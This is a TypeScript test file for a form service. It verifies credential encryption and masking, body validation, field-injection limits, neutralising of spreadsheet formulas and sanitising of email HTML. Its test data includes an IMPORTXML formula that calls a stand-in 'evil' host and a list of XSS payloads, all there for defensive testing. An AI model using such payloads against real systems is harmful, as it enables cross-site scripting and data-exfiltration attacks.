import { FieldKindEnum, FormStatusEnum } from '@kyndform/shared-types-enums'
import {
  Body,
  Controller,
  MiddlewareConsumer,
  Module,
  NestModule,
  Post,
  RequestMethod
} from '@nestjs/common'
import { NestFactory } from '@nestjs/core'
import * as assert from 'assert'
import { google } from 'googleapis'
import { AddressInfo } from 'net'

import { FormBodyMiddleware, JsonBodyMiddleware } from '../src/common/middleware'
import { HeadlessFormController } from '../src/controller/headless-form.controller'
import { DeleteFormResolver } from '../src/resolver/form/delete-form.resolver'
import { FormIntegrationsResolver } from '../src/resolver/form/form-integrations.resolver'
import { UpdateIntegrationSettingsResolver } from '../src/resolver/integration/update-integration-settings.resolver'
import { WorkspaceIntegrationResolver } from '../src/resolver/integration/workspace-integration.resolver'
import { DeleteFormInTrashSchedule } from '../src/schedule/delete-form-in-trash.schedule'
import { AppService } from '../src/service/app.service'
import { DataCleanupService } from '../src/service/data-cleanup.service'
import { IntegrationService } from '../src/service/integration.service'
import { sanitizeEmailHtml } from '../src/utils/email-html'
import {
  SECRET_SETTING_NAMES,
  canEncryptSecrets,
  decryptConfig,
  decryptSecret,
  encryptConfig,
  encryptSecret,
  isEncryptedSecret,
  maskConfig,
  restoreMaskedSecrets
} from '../src/utils/integration-secrets'
import { answersToHtml } from '@kyndform/answer-utils'

import * as apps from '../src/apps'
import { AllExceptionsFilter } from '../src/common/filter'
import { IntegrationQueue } from '../src/queue/integration-queue'
import './polyfill-node26'

const KEY = 'a-long-random-test-key-0123456789'
const MASK = '••••••••'

function testSecretEncryption() {
  const encrypted = encryptSecret('top-secret', KEY)
  assert.ok(isEncryptedSecret(encrypted) && !encrypted.includes('top-secret'))
  assert.notStrictEqual(encryptSecret('top-secret', KEY), encrypted)
  assert.strictEqual(decryptSecret(encrypted, KEY), 'top-secret')
  assert.strictEqual(decryptSecret('saved-before-encryption', KEY), 'saved-before-encryption')
  assert.throws(() => decryptSecret(encrypted, `${KEY}-changed`), /FORM_ENCRYPTION_KEY/)
  assert.throws(() => decryptSecret(`${encrypted.slice(0, -4)}AAAA`, KEY), /decrypted/)

  // The placeholder from .env.example must not be used.
  assert.strictEqual(canEncryptSecrets('key2'), false)
  assert.strictEqual(encryptSecret('x', 'key2'), 'x')
}

function testEveryCredentialSettingIsProtected() {
  for (const app of Object.values(apps) as any[]) {
    for (const { name } of app.settings || []) {
      if (/token|secret|key|webhook|password/i.test(name)) {
        assert.ok(SECRET_SETTING_NAMES.includes(name), `${app.id}.${name}`)
      }
    }
  }
}

function testMasking() {
  const stored = encryptConfig(
    new Map<string, any>([
      ['apiToken', 'secret'],
      ['webhookUrl', 'https://hooks.slack.com/services/T0/B0/xyz'],
      ['locationUid', 'L']
    ])
  )
  const masked = maskConfig(stored)
  assert.deepStrictEqual(masked, {
    apiToken: MASK,
    webhookUrl: `https://hooks.slack.com/${MASK}`,
    locationUid: 'L'
  })

  const restored = restoreMaskedSecrets({ ...masked, locationUid: 'L2' }, stored)
  assert.deepStrictEqual(restored, {
    config: {
      apiToken: 'secret',
      webhookUrl: 'https://hooks.slack.com/services/T0/B0/xyz',
      locationUid: 'L2'
    },
    unresolved: []
  })
  assert.strictEqual(restoreMaskedSecrets({ apiToken: 'new' }, stored).config.apiToken, 'new')
  assert.deepStrictEqual(restoreMaskedSecrets({ apiToken: `${MASK}x` }, stored).unresolved, [
    'apiToken'
  ])
  assert.deepStrictEqual(restoreMaskedSecrets({ apiToken: MASK }, null).unresolved, ['apiToken'])
}

/** Just enough of a Mongoose model for IntegrationService. */
function createStore(rows: any[]) {
  const matches = (row: any, query: any) =>
    Object.entries(query).every(([key, value]) =>
      key.startsWith('config.') ? row.config[key.slice(7)] === value : row[key] === value
    )
  const apply = (row: any, updates: any) => {
    for (const [key, value] of Object.entries({ ...updates, ...updates.$set })) {
      if (key.startsWith('$')) continue
      if (key.startsWith('config.')) row.config[key.slice(7)] = value
      else row[key] = value
    }
  }
  return {
    rows,
    find: (query: any) => {
      const found = rows.filter(row => matches(row, query))
      return Object.assign(Promise.resolve(found), {
        lean: async () => found.map(row => ({ ...row, config: { ...row.config } }))
      })
    },
    findOne: async (query: any) => rows.find(row => matches(row, query)) || null,
    updateOne: async (query: any, updates: any) => {
      const row = rows.find(item => matches(item, query))
      if (row) apply(row, updates)
      return { acknowledged: true, modifiedCount: row ? 1 : 0 }
    },
    findOneAndUpdate: async (query: any, updates: any) => {
      let row = rows.find(item => matches(item, query))
      if (!row) rows.push((row = { ...query, config: {} }))
      apply(row, updates)
      return row
    }
  }
}

function createIntegrationService(forms: any[], workspaces: any[] = []) {
  const formStore = createStore(forms)
  const workspaceStore = createStore(workspaces)
  const service = new IntegrationService(
    formStore as any,
    workspaceStore as any,
    {} as any,
    {} as any,
    {} as any
  )
  return { service, formStore, workspaceStore }
}

async function testExistingCredentialsAreEncryptedOnStart() {
  const row = { _id: 'i', id: 'i', formId: 'f', appId: 'podium', config: { apiToken: 'plain' } }
  const { service } = createIntegrationService(
    [row],
    [{ _id: 'w', config: { clientSecret: 's', locationUid: 'L' } }]
  )
  assert.strictEqual(await service.encryptStoredCredentials(), 2)
  assert.ok(isEncryptedSecret(row.config.apiToken))
  assert.strictEqual(decryptConfig(row.config).apiToken, 'plain')
  assert.strictEqual(await service.encryptStoredCredentials(), 0)
}

async function testCredentialsNeverLeaveTheServer() {
  const { service, formStore, workspaceStore } = createIntegrationService([
    {
      _id: 'i',
      id: 'i',
      formId: 'f',
      appId: 'podium',
      status: 1,
      config: { apiToken: 'plain-legacy', clientSecret: 'cs', locationUid: 'L' }
    }
  ])
  const [visible] = await new FormIntegrationsResolver(service).formIntegrations({ formId: 'f' })
  assert.deepStrictEqual(visible.config, { apiToken: MASK, clientSecret: MASK, locationUid: 'L' })

  // Saving the settings form without touching the credentials keeps them.
  const settings = new UpdateIntegrationSettingsResolver(new AppService(), service)
  await settings.updateIntegrationSettings({
    formId: 'f',
    appId: 'podium',
    config: { ...visible.config, clientSecret: 'changed', locationUid: 'L2' }
  })
  const [row] = formStore.rows
  assert.ok(isEncryptedSecret(row.config.apiToken) && isEncryptedSecret(row.config.clientSecret))
  assert.deepStrictEqual(decryptConfig(row.config), {
    apiToken: 'plain-legacy',
    clientSecret: 'changed',
    locationUid: 'L2'
  })
  await assert.rejects(
    settings.updateIntegrationSettings({
      formId: 'other',
      appId: 'podium',
      config: { apiToken: MASK }
    }),
    /full value for: apiToken/
  )

  // Sharing a form's masked credentials with the workspace copies the real ones.
  const workspace = new WorkspaceIntegrationResolver(new AppService(), service, {
    findByIdInTeam: async (id: string, team: string) => (id === 'f' && team === 't' ? {} : null)
  } as any)
  const share = (teamId: string) =>
    workspace.updateWorkspaceIntegrationSettings({ isOwner: true } as any, {
      teamId,
      appId: 'podium',
      formId: 'f',
      config: { apiToken: MASK, locationUid: 'L2' }
    })
  await share('t')
  assert.strictEqual(decryptConfig(workspaceStore.rows[0].config).apiToken, 'plain-legacy')
  await assert.rejects(share('someone-else'), /does not exist/)
  const [shown] = await workspace.workspaceIntegrations('t')
  assert.strictEqual(shown.config!.apiToken, MASK)

  await service.updateConfig('i', {})
  await service.updateWorkspaceIntegration('t', 'podium', { apiToken: 'refreshed' })
  assert.ok(isEncryptedSecret(workspaceStore.rows[0].config.apiToken))
}

async function testQueueDecryptsAndReportsUnreadableCredentials() {
  const attempts: any[] = []
  let received: any
  const deliver = (config: any) =>
    new IntegrationQueue(
      { findById: () => ({ run: async (args: any) => ((received = args.config), {}) }) } as any,
      {
        findById: async () => ({ config }),
        findWorkspaceIntegration: async () => null
      } as any,
      { findById: async () => ({ id: 's' }) } as any,
      { findById: async () => ({ id: 'f', teamId: 't' }) } as any,
      { recordAttempt: async (attempt: any) => attempts.push(attempt) } as any,
      {} as any
    ).process({ data: {}, attemptsMade: 0, opts: { attempts: 1 } } as any)

  await deliver(encryptConfig({ apiKey: 'k' }))
  assert.strictEqual(received.apiKey, 'k')

  await assert.rejects(deliver({ apiKey: encryptSecret('k', `${KEY}-old`) }), /decrypted/)
  assert.strictEqual(attempts[1].status, 'failed')
  assert.match(attempts[1].errorMessage, /Enter them again/)
}

async function testInvalidBodiesAreRejected() {
  @Controller()
  class EchoController {
    @Post('/echo')
    echo(@Body() body: any) {
      return { body }
    }
  }
  @Module({ controllers: [EchoController] })
  class EchoModule implements NestModule {
    configure(consumer: MiddlewareConsumer) {
      const routes = { path: '*', method: RequestMethod.ALL }
      consumer.apply(FormBodyMiddleware, JsonBodyMiddleware).forRoutes(routes)
    }
  }

  const app = await NestFactory.create(EchoModule, { bodyParser: false, logger: false })
  app.useGlobalFilters(new AllExceptionsFilter())
  await app.listen(0, '127.0.0.1')
  const url = `http://127.0.0.1:${(app.getHttpServer().address() as AddressInfo).port}/echo`
  const post = async (type: string, body: string) => {
    const res = await fetch(url, { method: 'POST', headers: { 'content-type': type }, body })
    return { status: res.status, json: await res.json() }
  }

  try {
    const broken = await post('application/json', '{"email": "a@b.co"')
    assert.strictEqual(broken.status, 400)
    assert.deepStrictEqual(broken.json.error, 'Invalid JSON in request body')
    const large = 'x'.repeat(1_100_000)
    assert.strictEqual((await post('application/json', `{"a":"${large}"}`)).status, 413)
    assert.strictEqual((await post('application/x-www-form-urlencoded', `a=${large}`)).status, 413)
    assert.deepStrictEqual((await post('application/json', '{"a":1}')).json, { body: { a: 1 } })
    assert.deepStrictEqual((await post('application/x-www-form-urlencoded', 'a=1')).json, {
      body: { a: '1' }
    })
    assert.strictEqual((await post('application/json', '')).status, 201)
  } finally {
    await app.close()
  }
}

async function testStrangersCannotAddFields() {
  const submit = async (form: any, body: any, isSpam = false) => {
    const updates: any[] = []
    let submission: any
    const stored = { id: 'f', name: 'F', hiddenFields: [], ...form }
    stored.settings = { active: true, filterSpam: isSpam, ...form.settings }
    const controller = new HeadlessFormController(
      { findById: async () => stored, update: async (_: string, u: any) => updates.push(u) } as any,
      { createWithinQuota: async (data: any) => ((submission = data), 'sub') } as any,
      { verifySpam: async () => true } as any,
      {} as any,
      { addQueue: async () => undefined } as any,
      { addQueue: async () => undefined } as any,
      { withLock: (_k: string, _t: string, callback: any) => callback() } as any
    )
    const res: any = { setHeader: () => undefined, json: (value: any) => value }
    res.status = () => res
    const req: any = { headers: { accept: 'application/json' }, body }
    await controller.submit('f', { ip: '1.1.1.1' } as any, req, res)
    return { updates, submission }
  }
  const fields = [{ id: 'email', title: 'Email', kind: FieldKindEnum.EMAIL }]
  const body = { email: 'a@b.co', junk: 'x', _evil: '1', utm_source: 'ads' }

  const existing = await submit({ fields }, body)
  assert.strictEqual(existing.updates[0].fields, undefined)
  assert.deepStrictEqual(existing.updates[0].hiddenFields, [
    { id: 'utm_source', name: 'utm_source' }
  ])
  // Nothing the visitor sent is lost.
  assert.deepStrictEqual(
    existing.submission.answers.map((a: any) => [a.title, a.value]),
    [
      ['Email', 'a@b.co'],
      ['Junk', 'x']
    ]
  )
  assert.strictEqual(existing.submission.hiddenFields.length, 2)

  const empty = [{ id: 't', title: 'Thanks', kind: FieldKindEnum.THANK_YOU }]
  assert.strictEqual((await submit({ fields: [] }, body)).updates[0].fields.length, 2)
  assert.strictEqual((await submit({ fields: empty }, body)).updates[0].fields.length, 3)
  const enabled = await submit({ fields, settings: { autoCreateFields: true } }, body)
  assert.deepStrictEqual(
    enabled.updates[0].fields.map((f: any) => f.title),
    ['Email', 'Junk']
  )
  const disabled = { fields: [], settings: { autoCreateFields: false } }
  assert.strictEqual((await submit(disabled, { junk: 'x' })).updates.length, 0)
  assert.strictEqual((await submit({ fields: [] }, body, true)).updates.length, 0)
}

async function testSheetsFormulasAreText() {
  const original = google.sheets
  let row: any[] = []
  try {
    ;(google as any).sheets = () => ({
      spreadsheets: {
        values: {
          append: async ({ requestBody }: any) => {
            row = requestBody.values[0]
            return { status: 200, data: {} }
          }
        }
      }
    })
    const values = ['=IMPORTXML("http://evil")', ' +1604', 'Gary', 5, { a: 1 }]
    await apps.googleSheets.run({
      config: { spreadsheetId: 's', clientEmail: 'e', privateKey: 'k' },
      form: { fields: values.map((_, id) => ({ id })) } as any,
      submission: { id: 's', answers: values.map((value, id) => ({ id, value })) } as any
    })
  } finally {
    ;(google as any).sheets = original
  }
  assert.deepStrictEqual(row.slice(2), [
    `'=IMPORTXML("http://evil")`,
    `' +1604`,
    'Gary',
    '5',
    '{"a":1}'
  ])
}

function testEmailHtml() {
  const answers: any[] = [
    { id: '1', title: 'Name <b>', kind: FieldKindEnum.SHORT_TEXT, value: '<img src=x> & "q"' },
    { id: '2', title: 'Mail', kind: FieldKindEnum.EMAIL, value: 'a@b.co' },
    { id: '3', title: 'Long', kind: FieldKindEnum.LONG_TEXT, value: 'one\ntwo' },
    { id: '4', title: 'Yes', kind: FieldKindEnum.YES_NO, value: true },
    {
      id: '5',
      title: 'Photo',
      kind: FieldKindEnum.FILE_UPLOAD,
      value: { filename: 'ring.png', url: 'https://x.co/ring.png?a=1&b=2' }
    },
    {
      id: '6',
      title: 'Sign',
      kind: FieldKindEnum.SIGNATURE,
      value: 'data:image/png;base64,iVBORw0KGgo='
    }
  ]
  // Our own markup has to come through untouched.
  const html = answersToHtml(answers)
  assert.strictEqual(sanitizeEmailHtml(html), html)

  const attacks: Array<[string, string]> = [
    ['<img src=x onerror=alert(1)>', ''],
    ['<img src="https://x.co/a.png" onerror="alert(1)">', '<img src="https://x.co/a.png" />'],
    ['<a href="java\nscript:alert(1)" onclick=x>hi</a>', '<a>hi</a>'],
    ['<p style="background:url(//evil)">x</p>', '<p>x</p>'],
    ['<scr<script>x</script>ipt>alert(1)</script>', '&lt;script>alert(1)'],
    ['<script>alert(1)', ''],
    ['<style>*{display:none}</style>ok', 'ok'],
    ['<form action="//evil"><input></form>', ''],
    ['<!-- <b> -->ok<!-- x', 'ok'],
    [
      '<img src="https://x.co/a.png" alt="a>b" onload=x',
      '&lt;img src="https://x.co/a.png" alt="a>b" onload=x'
    ]
  ]
  for (const [input, expected] of attacks) {
    const output = sanitizeEmailHtml(input)
    if (input.startsWith('<scr<')) assert.ok(!/<script/i.test(output), output)
    else assert.strictEqual(output, expected, input)
  }
}

async function testDeletedFormsLeaveNothingBehind() {
  let deleted: Record<string, any> = {}
  const events: string[] = []
  const model = (name: string) =>
    ({
      deleteMany: async (query: any) => {
        deleted[name] = query
      }
    }) as any
  const cleanup = new DataCleanupService(
    { deleteAll: async (ids: string[]) => (deleted.submissions = ids) } as any,
    model('integrations'),
    model('logs'),
    model('analytics'),
    model('reports'),
    model('ipLimits'),
    model('workspace')
  )

  await cleanup.deleteFormData([undefined as any])
  await cleanup.deleteWorkspaceData('')
  assert.deepStrictEqual(deleted, {})

  const query = { formId: { $in: ['a'] } }
  await cleanup.deleteFormData(['a'])
  assert.deepStrictEqual(deleted, {
    integrations: query,
    submissions: ['a'],
    logs: query,
    analytics: query,
    reports: query,
    ipLimits: query
  })
  deleted = {}
  await cleanup.deleteWorkspaceData('t')
  assert.deepStrictEqual(deleted, { workspace: { teamId: 't' } })

  const formService = {
    findAllInTrash: async () => [{ id: 'a' }],
    delete: async () => events.push('form')
  }
  const recorder = { deleteFormData: async (ids: string[]) => events.push(`data:${ids}`) }
  await new DeleteFormInTrashSchedule(formService as any, recorder as any).deleteFormInTrash()
  assert.deepStrictEqual(events, ['data:a', 'form'])

  events.length = 0
  const resolver = new DeleteFormResolver(formService as any, recorder as any)
  await assert.rejects(
    resolver.deleteForm({ status: FormStatusEnum.NORMAL } as any, { formId: 'a' }),
    /trash/
  )
  assert.deepStrictEqual(events, [])
  await resolver.deleteForm({ status: FormStatusEnum.TRASH } as any, { formId: 'a' })
  assert.deepStrictEqual(events, ['data:a', 'form'])
}

async function run() {
  assert.ok(canEncryptSecrets(), 'run with a FORM_ENCRYPTION_KEY of at least 16 characters')
  testSecretEncryption()
  testEveryCredentialSettingIsProtected()
  testMasking()
  await testExistingCredentialsAreEncryptedOnStart()
  await testCredentialsNeverLeaveTheServer()
  await testQueueDecryptsAndReportsUnreadableCredentials()
  await testInvalidBodiesAreRejected()
  await testStrangersCannotAddFields()
  await testSheetsFormulasAreText()
  testEmailHtml()
  await testDeletedFormsLeaveNothingBehind()
  console.log('security-hardening tests passed!')
}

if (require.main === module) {
  run().catch(error => {
    console.error(error)
    process.exitCode = 1
  })
}
